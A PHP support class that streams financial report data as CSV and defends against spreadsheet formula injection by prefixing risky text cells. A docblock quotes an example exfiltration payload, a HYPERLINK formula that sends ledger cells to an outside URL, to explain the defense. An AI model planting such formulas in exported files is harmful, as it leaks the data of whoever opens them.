<?php

namespace App\Support;

use RuntimeException;
use Symfony\Component\HttpFoundation\StreamedResponse;

/**
 * Streams report data as CSV.
 *
 * Reports are otherwise only viewable in the browser or as a print layout,
 * neither of which lets an accountant reconcile figures in a spreadsheet or
 * an agency move its data to another system. CSV is a non-proprietary,
 * openly specified format readable without this software.
 */
final class Csv
{
    /**
     * Characters that make a spreadsheet treat a cell as a formula rather
     * than as text, including the tab and carriage return that Excel strips
     * before deciding.
     */
    private const FORMULA_TRIGGERS = ['=', '+', '-', '@', "\t", "\r"];

    /**
     * @param  list<string>  $headers
     * @param  iterable<array<int, string|int|float|null>>  $rows
     */
    public static function download(string $filename, array $headers, iterable $rows): StreamedResponse
    {
        return response()->streamDownload(function () use ($headers, $rows): void {
            $handle = fopen('php://output', 'w');

            if ($handle === false) {
                throw new RuntimeException('Unable to open the output stream for CSV export.');
            }

            try {
                // Excel assumes the system's legacy encoding unless a UTF-8
                // byte order mark says otherwise, which mangles peso signs and
                // any non-ASCII payee name.
                fwrite($handle, "\xEF\xBB\xBF");

                fputcsv($handle, $headers, ',', '"', '');

                foreach ($rows as $row) {
                    fputcsv($handle, array_map(self::neutralize(...), $row), ',', '"', '');
                }
            } finally {
                fclose($handle);
            }
        }, $filename, [
            'Content-Type' => 'text/csv; charset=UTF-8',
        ]);
    }

    /**
     * Defuse spreadsheet formula injection.
     *
     * Particulars and payee names are free text, and a field beginning with
     * "=", "+", "-", "@", a tab, or a carriage return is evaluated as a live
     * formula when the file is opened — so `=HYPERLINK("http://…"&A1,"x")`
     * saved as a JEV particulars would exfiltrate the surrounding ledger from
     * whoever opens the export. CSV quoting does not help: it is stripped
     * before the spreadsheet decides what the cell means.
     *
     * Numeric values are left alone. Prefixing them would turn every negative
     * amount into text and break the arithmetic the export exists to support,
     * and a number cannot be a formula.
     */
    private static function neutralize(string|int|float|null $value): string|int|float|null
    {
        if (! is_string($value) || is_numeric($value)) {
            return $value;
        }

        // Inspect the first non-whitespace character, not the first character.
        // Whether a spreadsheet trims " =SUM(A1)" before deciding the cell is
        // a formula varies by application and importer, so leading whitespace
        // must not be a way around this.
        $trimmed = ltrim($value);

        if ($trimmed === '') {
            return $value;
        }

        return in_array($trimmed[0], self::FORMULA_TRIGGERS, true)
            ? "'".$value
            : $value;
    }
}
